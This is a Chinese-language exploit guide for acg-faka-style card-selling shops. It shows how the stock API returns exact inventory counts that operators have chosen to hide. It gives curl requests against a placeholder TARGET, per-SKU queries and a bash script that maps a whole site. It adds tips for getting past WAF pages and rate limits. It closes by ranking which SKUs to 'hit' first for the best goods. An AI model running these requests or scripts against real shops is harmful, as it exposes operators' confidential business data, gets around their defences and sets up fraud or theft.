# 发卡站 /user/api/index/stock 绕过 inventory_hidden 的精确库存泄露

## 0. 适用面与指纹

- 路由族 `/user/api/index/<action>`（驼峰 action：`commodity` / `stock` / `secret` / `query` / `card`），
  响应统一 JSON 信封 `{"code":200,"data":...}`。
- 与 acg-faka（异次元发卡）同型；同库另有 acg-faka 用户端 API 访问控制基准条目
  （code: `acg-faka-异次元发卡-免登录用户-api-访问控制模型与判定基准-secret-query-commodity-card`），
  本条目只补 `stock` 这一条，不重复 commodity/secret/query/card 的判定。
- 判型辅助（不做单一依赖）：`/user/api/index/commodity` 是否免登录可读、cookie 是否为 `ACG-SHOP`、
  静态资源是否 `hc-*` 主题类、后台是否 `/user/authentication/login`。
- **注意**：`/user/api/index/*` 本身在设计上就是免登录的（UserVisitor 只识别访客），
  所以「匿名能调」不构成漏洞；本条的可利用点是**服务端未对 inventory_hidden 做同等判定**，
  导致运营方主观上「已隐藏」的库存数据仍是可读的。

## 1. 原理

商品表有 `inventory_hidden` 字段（1=隐藏精确库存）。
前端渲染时若 `inventory_hidden=1`，把 `stock` 换成文案标签（「库存爆棚」「充足」「非常多」…）。
但 `stock` action 只读取商品/规格的计数并直接回 `stock_raw`，没有复用展示层的隐藏判断：

- `stock_raw`：精确可售数量
- `stock`：给前端用的文案档位
- `stock_state`：库存状态枚举
- `reservation_enabled`：是否开启预占
- `manual_delivery`：是否人工发货

即「展示层隐藏 ≠ 接口层隐藏」。

## 2. 步骤

### 2.1 枚举商品面

```bash
curl -s --noproxy '*' \
  "https://TARGET/user/api/index/commodity?limit=100&page=1" \
  | jq -c '.data[] | {id,name,price,stock,inventory_hidden}'
```

关注 `inventory_hidden==1` 的条目（这些是运营方刻意隐藏库存的），以及 `price` 与 `name`
里区分「账号 / 兑换凭证 / 质保档次」的产品线。

`limit=0` 在该系列里通常被当作「返回全部」，可一页拉全站；分页时递增 `page`。

### 2.2 读单商品精确库存

```bash
curl -s --noproxy '*' -X POST https://TARGET/user/api/index/stock \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  -H 'X-Requested-With: XMLHttpRequest' \
  --data 'item_id=51&num=1'
```

期望：

```json
{"code":200,"data":{"stock":"非常多","stock_raw":196,"stock_state":4,
 "reservation_enabled":true,"manual_delivery":0}}
```

判据：`stock` 是文案、`stock_raw` 是精数 ⇒ 隐藏被绕过。

### 2.3 逐规格（SKU）读取

多规格商品（如「渠道1/渠道2/渠道3」×「质保开通/质保全程」）传 `race`，值为后台规格名原文：

```bash
curl -s --noproxy '*' -X POST https://TARGET/user/api/index/stock \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data-urlencode 'item_id=51' \
  --data-urlencode 'num=1' \
  --data-urlencode 'race=渠道1:质保全程兑换凭证'
```

规格名从哪来：商品详情接口（同族 `commodityDetail`）或商品页前端 JSON/JS 里通常有完整
`race`/`sku` 列表；也可从前台 HTML 的规格按钮 `data-*` 属性取。

### 2.4 批量测绘脚本

```bash
#!/usr/bin/env bash
# 用法: ./stock_scan.sh https://TARGET
B=${1%/}
UA='Mozilla/5.0'
OUT=stock_baseline.json

curl -s --noproxy '*' -A "$UA" "$B/user/api/index/commodity?limit=0&page=1" -o "$OUT"
jq -r '.data[] | [.id, .inventory_hidden, .stock] | @tsv' "$OUT" | while IFS=$'\t' read -r id hid label; do
  raw=$(curl -s --noproxy '*' -A "$UA" -X POST "$B/user/api/index/stock" \
        -H 'Content-Type: application/x-www-form-urlencoded' \
        --data "item_id=$id&num=1" | jq -r '.data.stock_raw // "-"')
  echo -e "$id\thidden=$hid\tlabel=$label\tstock_raw=$raw"
  sleep 0.4
done | tee stock_scan.tsv
```

有 SKU 列表时可再对每个 `item_id` × `race` 组合跑一遍，落盘 `sku_stock.json`。

## 3. 判据汇总

| 观察 | 结论 |
|---|---|
| commodity 里 `inventory_hidden=1` 且 `stock` 为中文标签 | 前端已隐藏 |
| `POST /user/api/index/stock` 同 item 返回 `stock_raw` 数字 | 隐藏被绕过，成立 |
| 传 `race` 后 `stock_raw` 随规格变化 | 可按 SKU 精确测绘 |
| `stock_raw` 为 0 但前台仍显「充足」 | 更值得记：展示与真实库存脱节，可能超卖 |

## 4. 失败排查

- **返回 HTML / WAF 页**：看 `Content-Type`；换 `X-Requested-With: XMLHttpRequest`、补 `Referer`、降速重试。
- **`code!=200`**：商品下架/删除/参数名错（是 `item_id` 与 `num`，不是 `id`/`qty`）。
- **传 race 后数值等于不传时的值**：规格名不完全匹配（全角冒号、空格、前后缀差异），
  从商品详情/前端 JS 里抄原文，或先不传 race 拿合计值。
- **本机代理污染**：`HTTP_PROXY/-HTTPS_PROXY` 存在时 curl/python-urllib 会走代理，
  必须 `--noproxy '*'` 或 `http.client` 直连，否则 502/9 字节响应会被误判成「接口不存在」。
- **限流**：同族接口常见 `Throttle::tooMany`（如 40 次/600s）。测绘够用即停，
  批量时 ≥0.3s/请求，遇「请求过于频繁」退避 60s。

## 5. 后续价值（为什么要读这个库存）

在自动发卡站上，准确库存直接决定打法顺序：

1. 只挑 `stock_raw > 0` 的商品下单，避免对空库存反复下单造成无效订单/风控。
2. 按 `stock_raw` 从大到小排序，优先打「有货且量大」的 SKU。
3. 相邻快照对比 `stock_raw` 变化率 ⇒ 判断补货节奏与自动发货队列活跃度。
4. 与价格交叉：单价低而库存大的 SKU 往往是同一账号池的廉价档，取货价值最高。